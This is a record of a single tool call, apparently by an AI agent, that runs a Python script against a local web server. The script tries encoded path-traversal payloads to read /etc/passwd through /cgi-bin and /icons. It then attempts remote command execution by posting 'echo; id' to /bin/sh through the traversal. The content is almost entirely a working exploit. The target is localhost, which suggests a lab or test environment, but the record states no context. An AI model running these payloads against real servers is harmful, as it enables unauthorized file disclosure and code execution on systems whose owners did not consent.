# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'EOF'\nimport socket\ndef req(path, method='GET', body=None):\n    s=socket.create_connection(('127.0.0.1',32824),5)\n    b = body.encode() if body else b''\n    r=f\"{method} {path} HTTP/1.1\\r\\nHost: 127.0.0.1:32824\\r\\nConnection: close\\r\\nContent-Length: {len(b)}\\r\\n\\r\\n\".encode()+b\n    s.sendall(r)\n    d=b''\n    while True:\n        c=s.recv(65536)\n        if not c: break\n        d+=c\n    s.close()\n    return d\nprefixes=['','/icons','/cgi-bin','/cgi-bin/']\npays=['/.%2e/.%2e/.%2e/.%2e','/.%2e/.%2e/.%2e/.%2e/.%2e','/.%%32e%%32e/.%%32e%%32e/.%%32e%%32e/.%%32e%%32e','/.%%32%65%%32%65/.%%32%65%%32%65/.%%32%65%%32%65/.%%32%65%%32%65','/..%2f..%2f..%2f..%2f','/%2e%2e/%2e%2e/%2e%2e/%2e%2e']\nfor p in prefixes:\n  for pay in pays:\n    path=p+pay+'/etc/passwd'\n    d=req(path)\n    line=d.split(b'\\r\\n')[0].decode()\n    if '200' in line or b'root:' in d:\n        print('HIT',path,line); print(d[:600])\n# RCE\nd=req('/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh','POST','echo; id')\nprint('RCE1',d.split(b'\\r\\n')[0])\nif b'uid=' in d: print(d[200:800])\nd=req('/cgi-bin/.%%32e%%32e/.%%32e%%32e/.%%32e%%32e/.%%32e%%32e/bin/sh','POST','echo; id')\nprint('RCE2',d.split(b'\\r\\n')[0])\nif b'uid=' in d: print(d[200:800])\nEOF"},"identifier":"raw_matrix_v2"}
```

